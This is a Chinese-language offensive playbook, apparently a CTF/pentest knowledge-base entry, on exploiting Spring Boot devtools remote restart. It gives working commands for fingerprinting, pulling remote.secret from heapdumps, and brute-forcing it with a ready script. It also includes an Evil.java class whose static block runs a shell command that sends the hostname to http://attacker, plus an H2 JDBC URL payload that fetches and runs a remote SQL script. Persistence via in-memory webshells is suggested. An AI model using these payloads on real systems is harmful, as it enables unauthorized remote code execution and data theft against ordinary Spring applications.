---
title: Spring Boot devtools 远程重启与 class 热替换利用
categories: ["web"]
topics: ["devtools 远程重启", "restartedMain 指纹", "LiveReload 35729", "remote.secret 泄露与爆破", "class 热替换落 shell"]
signals: ["spring.devtools.remote.secret", "restartedMain", "livereload.js", "35729", "RemoteSpringApplication"]
load_when: 目标疑似启用 spring-boot-devtools（线程名 restartedMain、35729 存活、配置泄露 secret）时加载
---

# Spring Boot devtools 远程重启与 class 热替换利用

> **适用版本**：Spring Boot 1.3–3.x 的 `spring-boot-devtools`；H2/JPA 无关；依赖 spring-boot-devtools 的 remote 支持（1.3 引入，后续小版本有调整）
> **最后更新**：2026-12-06
> **覆盖**：devtools 三组件、指纹识别、远程重启协议与鉴权头、secret 获取与爆破、上传 class 触发重载、LiveReload 35729、写 shell 的前提与限制
> **参考**：见文末「参考来源」

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：`/actuator/threaddump` 或任意异常栈里出现线程名 `restartedMain`；或 `http://target:35729/livereload.js` 有响应；或 `/actuator/env` 里出现 `spring.devtools.*`。

```bash
# 1) 线程名指纹（devtools 用 RestartClassLoader 起 restartedMain）
curl -s http://target/actuator/threaddump | grep -Eo 'restartedMain|main' | sort | uniq -c
# 2) LiveReload 指纹（默认端口 35729）
curl -s -o /dev/null -w '%{http_code}\n' http://target:35729/livereload.js
curl -s http://target:35729/livereload.js | head -n 5
# 3) 配置指纹
curl -s http://target/actuator/env | grep -Eo 'spring\.devtools\.[a-z.]+' | sort -u
curl -s http://target/actuator/configprops | grep -Ei 'devtools|livereload'
# 4) 打包内是否含 devtools（能下载 jar 时）
curl -s -o /tmp/app.jar http://target/download/app.jar && unzip -l /tmp/app.jar | grep -i devtools
```

| 现象 | 推断 |
| --- | --- |
| threaddump 有 `restartedMain` | devtools 的 restart 类加载器生效，重启能力在线 |
| 35729 返回 `livereload.js` | LiveReload 开启，devtools 存在强证据 |
| `/actuator/env` 含 `spring.devtools.remote.secret` | 远程重启服务端已注册，只差 secret |
| `/actuator/restart` 返回 200/405 | Spring Cloud 的 `RestartEndpoint` 存在（非 devtools） |
| jar 里 `BOOT-INF/lib/spring-boot-devtools-*.jar` | 依赖被打进产物，但不代表 restart 生效 |
| 访问 `/restart` 返回 404 | 服务端未注册远程重启（secret 缺失或重启被禁用） |

注意区分：「devtools 在 classpath」≠「远程重启可用」。远程重启需要 `spring.devtools.remote.secret` 且 restart 未被生产模式禁用。

## 核心知识点

### devtools 的三个组件

- **restart**：`RestartClassLoader` 隔离业务类，`RestartApplicationListener` 监听文件变化并重启上下文，业务线程名为 `restartedMain`（原线程是 `main`）。
- **LiveReload**：内置服务端，默认端口 `35729`，提供 `livereload.js` 与 WebSocket 通道，用于浏览器自动刷新。
- **remote**：`spring.devtools.remote.secret` 存在时在应用内注册 HTTP 接收端（默认路径 `/restart`），配合客户端 `org.springframework.boot.devtools.RemoteSpringApplication` 把本地变更推到远端并触发重启。

### 生效条件与「生产是否可用」

- 官方定位：devtools 是开发期工具，打包成可执行 jar 后（`java -jar`）restart 默认关闭，因为类来自 `BOOT-INF` 而非可监控目录。
- 但显式设置 `spring.devtools.restart.enabled=true`、或以 war 部署在外部 Tomcat、或从 IDE/解压目录启动时，restart 往往仍生效（需按目标部署方式实测）。
- 依赖 scope：`spring-boot-devtools` 通常是 `optional` + `runtime`，Maven/Gradle 打包默认会带进产物，这是「生产出现 devtools」的常见原因。
- 结论：先确认线程名与 secret，再谈利用；只有 jar 里有 devtools 不足以下结论。

### 远程重启的 HTTP 协议

- 服务端由 `spring.devtools.remote.secret` 触发注册，处理器为 `HttpRestartServer`（挂在 `/restart`），前置鉴权是 `RemoteSecretAccessManager`。
- 鉴权方式：请求头携带 secret，头名在 `RemoteSecretAccessManager` 里定义（常见为 `X-AUTH-TOKEN`），不同版本可能不同，必须以目标版本源码为准（需实测/需核实）。
- 请求体：变更的 class/resource 集合（客户端把本地变化打包上传），服务端写入后交由 `RestartServer` 重建类加载器并重启上下文。
- 客户端侧：`RemoteSpringApplication` 从自身 classpath 的 `application.properties` 或 `-Dspring.devtools.remote.secret=` 读 secret，因此攻击者本地要有一份同 secret 的配置。
- 由此推出的攻击面：只要能拿到 secret，就可以用官方客户端「合法」地把任意 class 塞进目标类路径。

### `/actuator/restart` 与 `restartedMain` 的关系

- Spring Boot Actuator 本身没有 restart 端点；`/actuator/restart` 来自 Spring Cloud Commons 的 `RestartEndpoint`，需 `management.endpoint.restart.enabled=true` 才暴露。
- `RestartEndpoint` 只重启 ApplicationContext，不接受上传，作用是把「改了配置/环境」变成「重新绑定生效」，常与 `/actuator/env` 组合。
- `restartedMain` 是 devtools 自己的线程名，出现在 threaddump、异常栈、日志的 `[restartedMain]` 前缀里，是最可靠的 devtools 指纹。
- 两者可同时存在：devtools 提供代码推送，`RestartEndpoint` 提供配置生效，攻击链上互补。

### LiveReload 35729 的利用面

- `GET /livereload.js` 返回客户端脚本，`ws://host:35729/livereload` 是协议通道，可向已连接浏览器推送刷新指令。
- 本身不执行服务端代码，价值在于：确认 devtools 存在、判断开发环境、必要时对管理员浏览器做社工式刷新。
- 端口常独立于 8080，扫描时单列：`nmap -p 35729 --open target`；容器化部署时可能未映射出来。
- 关闭方式 `spring.devtools.livereload.enabled=false`，因此 35729 不通不代表 devtools 不存在。

### class 热替换写 shell 的前提

- 需要目标类路径目录可写：`target/classes`、解压后的 `BOOT-INF/classes`、外部 Tomcat 的 `WEB-INF/classes`。
- 上传的类只有在被**重新加载并实例化**时才执行，因此通常替换一个启动即加载的类（`@Configuration`、`@Controller`、`Application`），把命令塞进静态块或构造器。
- 编译目标版本必须 ≤ 目标 JDK（`--release 8` 最稳），否则 `UnsupportedClassVersionError`。
- 直接写 JSP 需要内嵌 Tomcat 的 docBase 可写且 JSP Servlet 已注册；`java -jar` 场景通常没有 `src/main/webapp` 目录，落 JSP 概率低（需实测）。
- 更稳的落地：替换现有 Controller 的类文件，在静态块里起线程执行命令，避免依赖 JSP。

## 攻击链与解题流程

### Step 1：确认 devtools 与远程重启入口

**目的**：区分「只是带了依赖」和「restart + remote 真在线」。
**命令**：

```bash
curl -s http://target/actuator/threaddump | grep -c restartedMain
curl -s -o /dev/null -w '%{http_code}\n' http://target:35729/livereload.js
for p in /restart /actuator/restart /actuator/env /actuator/configprops; do
  printf '%-22s' "$p"; curl -s -o /dev/null -w '%{http_code}\n' "http://target$p"
done
```

**前提**：Actuator 可访问或端口可探。
**失败分支**：threaddump 无 `restartedMain` 且 35729 不通，基本可放弃本方向，转 H2/JDBC 注入或常规漏洞。

### Step 2：拿到 secret

**目的**：远程重启的鉴权就是这一串字符串。
**命令**：

```bash
# 2a 配置泄露：env / configprops / heapdump / 源码仓库 / 报错页
curl -s http://target/actuator/env | grep -A3 -i 'devtools'
curl -s -o /tmp/heap.hprof http://target/actuator/heapdump && strings /tmp/heap.hprof | grep -i 'devtools.remote'
# 2b 常见弱值先试
for s in secret devtools changeme password 123456 admin; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST http://target/restart -H "X-AUTH-TOKEN: $s" --data-binary @/dev/null)
  echo "$s -> $code"
done
```

**前提**：Actuator 暴露或存在配置泄露。
**失败分支**：全 401/403 说明 secret 不在字典里，回到源码/备份/`.git` 里找 `application*.properties`。

### Step 3：本地准备客户端与 payload 类

**目的**：用官方客户端把改动推过去，避免手写协议。
**命令**：

```bash
# 3a 本地起客户端（classpath 需含 spring-boot-devtools 与业务 jar）
java -cp "app.jar:spring-boot-devtools-2.7.18.jar" \
  -Dspring.devtools.remote.secret=<secret> \
  org.springframework.boot.devtools.RemoteSpringApplication http://target:8080
# 3b 编译 payload 类（对齐目标字节码版本）
javac --release 8 -cp app.jar -d out/ Evil.java
```

**前提**：本地 JDK 与目标大版本兼容；能改到被监控的源码/class 目录。
**失败分支**：客户端报 `Unable to connect` 检查路径与端口；`Secret mismatch` 说明 secret 错。

### Step 4：触发重载并验证执行

**目的**：确认类被加载、命令被执行。
**命令**：

```bash
# 手写协议时（头名与 body 格式必须按目标版本核对）
curl -i -X POST 'http://target/restart' \
  -H 'X-AUTH-TOKEN: <secret>' \
  -H 'Content-Type: application/octet-stream' \
  --data-binary @changed-classes.bin
# 用 DNSLog / 出网回连确认
curl -s "http://attacker/log?x=$(date +%s)"
```

**前提**：Step 2 的 secret 正确，服务端 restart 未被禁用。
**失败分支**：200 但无执行，检查上传的类是否真的被重新加载（可先替换 Controller 加日志）；5xx 看服务端日志中的类加载异常。

### Step 5：持久化与横向

**目的**：把一次性执行变成稳定入口。
**命令**：

```bash
# 5a 结合 /actuator/env 写配置（若 env 可 POST）
curl -s -X POST http://target/actuator/env -H 'Content-Type: application/json' \
  -d '{"name":"spring.datasource.url","value":"jdbc:h2:mem:x;INIT=RUNSCRIPT FROM '\''http://attacker/x.sql'\''"}'
curl -s -X POST http://target/actuator/refresh
# 5b 若 web 目录可写，落 JSP/静态资源（前提见核心知识点）
ls -ld /app/static /app/target/classes 2>/dev/null
```

**前提**：Actuator 写权限或文件系统写权限。
**失败分支**：env 返回 405 说明只读（Boot 2.6+ 默认只读），改走 Step 4 的类替换。

## 常见变体与绕过

- **secret 为弱值**：`secret`、`devtools`、`changeme`、项目名，先跑小字典；正式爆破注意 401 与 200 的差异。
- **secret 从 heapdump 提取**：`/actuator/heapdump` 下载后 `strings` 搜 `spring.devtools.remote.secret`，比爆破快得多。
- **`/actuator/env` 直接设置 secret**：env 可写时先 `POST` 写入再触发重启，等于自造入口（需重启后生效）。
- **只有 `/actuator/restart`（Spring Cloud）**：不能上传类，但能把 `spring.datasource.url` 之类改动生效，转 JDBC URL 注入链。
- **war + 外部 Tomcat**：devtools 的生产禁用逻辑不适用，restart 常仍生效，是历史 writeup 的主要场景。
- **反代只放行部分路径**：`/restart` 被挡时试 `/restart/`、`/actuator/restart`、大小写与 `;jsessionid` 后缀变形。
- **LiveReload 单独利用**：对已连接的开发者浏览器推送刷新，配合本地文件替换做社工，不碰服务端。
- **devtools 被禁但 jar 里有**：确认 `spring.devtools.restart.enabled=false` 与启动方式，别把「有依赖」当「可利用」。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本/说明 | 用途 |
| --- | --- | --- |
| spring-boot-devtools | 与目标同版本（如 2.7.18 / 3.2.x） | 本地 `RemoteSpringApplication` 客户端 |
| JDK | 8 / 11 / 17 | 编译 payload，`--release` 对齐目标 |
| curl | ≥7.68 | 手写 `/restart` 请求与 Actuator 探测 |
| nmap | 最新 | 扫 35729、Actuator 端口 |
| jadx / CFR | 最新 | 反编译确认头名与协议字段 |
| ysoserial | 0.0.6 | 其它链路的 gadget（非本链必需） |

### 模板 1：探测 + secret 爆破

```bash
#!/usr/bin/env bash
# 用法: ./devtools.sh http://target:8080 /path/to/wordlist.txt
T="$1"; WL="$2"
echo "[*] restartedMain: $(curl -s "$T/actuator/threaddump" | grep -c restartedMain)"
echo "[*] livereload: $(curl -s -o /dev/null -w '%{http_code}' "${T/8080/35729}/livereload.js")"
while read -r s; do
  code=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$T/restart" \
    -H "X-AUTH-TOKEN: $s" -H 'Content-Type: application/octet-stream' --data-binary 'x')
  [ "$code" != "401" ] && [ "$code" != "403" ] && echo "[+] candidate: $s ($code)"
done < "$WL"
```

### 模板 2：payload 类（静态块执行）

```java
// Evil.java —— 替换目标里启动即加载的类，编译: javac --release 8 Evil.java
public class Evil {
    static {
        try {
            Runtime.getRuntime().exec(new String[]{"bash", "-c",
                "curl http://attacker/hit?h=$(hostname)"});
        } catch (Exception ignored) {
        }
    }
    public static void main(String[] a) {
    }
}
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 把 jar 里有 devtools 当可利用 | `/restart` 404，threaddump 无 `restartedMain` | 两条指纹同时确认再继续 |
| 鉴权头名写错 | 始终 401，换 secret 无用 | 反编译 `RemoteSecretAccessManager` 看常量 |
| 编译版本过高 | 服务端 `UnsupportedClassVersionError` | `javac --release 8` 重编 |
| 替换了不被加载的类 | 上传成功但无执行 | 换成 `@Controller` 等启动即加载类 |
| 传完不触发重启 | 文件落地但内存未更新 | 观察日志 `Restarting due to...` 或再发一次 |
| 以为 restart 端点等于远程重启 | `/actuator/restart` 只重启上下文 | 看它是否接受 body / 是否来自 spring-cloud |
| LiveReload 端口不通就放弃 | 35729 超时 | 看 `/actuator/env` 的 `spring.devtools.*` 佐证 |
| 生产模式默认禁用 restart | 客户端连接成功但服务端不重载 | 确认启动方式与 `restart.enabled` 配置 |
| 忽略 secret 长度/格式 | 爆破全 401 | 从 heapdump/配置泄露取原文再试 |

## 进阶方向

- 结合 `/actuator/heapdump` 与 OQL 精确提取 `spring.devtools.remote.secret`，避免大字典。
- 研究 devtools 上传流的序列化格式，手写最小请求体，摆脱官方客户端依赖（需按版本逆向）。
- 用类替换做内存马：在静态块中注册 Filter/Listener，实现不落盘持久化。
- 与 JDBC URL 注入联动：用 `/actuator/restart` 让 `spring.datasource.url` 变更生效，见 `web-springboot-jdbc-url-injection.md`。
- 评估 war 部署在外部 Tomcat 时的利用差异，关注 `WEB-INF/classes` 可写性与类加载顺序。

## 参考来源

1. Spring Boot — Developer Tools（Remote Update 章节） — https://docs.spring.io/spring-boot/docs/current/reference/html/using.html（访问于 2026-12-06）
2. Spring Boot — RemoteSpringApplication Javadoc — https://docs.spring.io/spring-boot/docs/current/api/org/springframework/boot/devtools/RemoteSpringApplication.html（访问于 2026-12-06）
3. Spring Boot — devtools 源码目录（RemoteSecretAccessManager / HttpRestartServer） — https://github.com/spring-projects/spring-boot（访问于 2026-12-06）
4. Spring Boot Actuator — Endpoints 参考 — https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html（访问于 2026-12-06）
5. Spring Cloud Commons — RestartEndpoint 文档 — https://docs.spring.io/spring-cloud-commons/docs/current/reference/html/（访问于 2026-12-06）
6. LiveReload — 协议说明 — https://livereload.com/（访问于 2026-12-06）
7. Spring Boot — Common Application Properties（devtools.*） — https://docs.spring.io/spring-boot/docs/current/reference/html/application-properties.html（访问于 2026-12-06）
8. Spring Boot — Packaging 与 devtools 生产禁用说明 — https://docs.spring.io/spring-boot/docs/current/reference/html/using.html#using.devtools（访问于 2026-12-06）
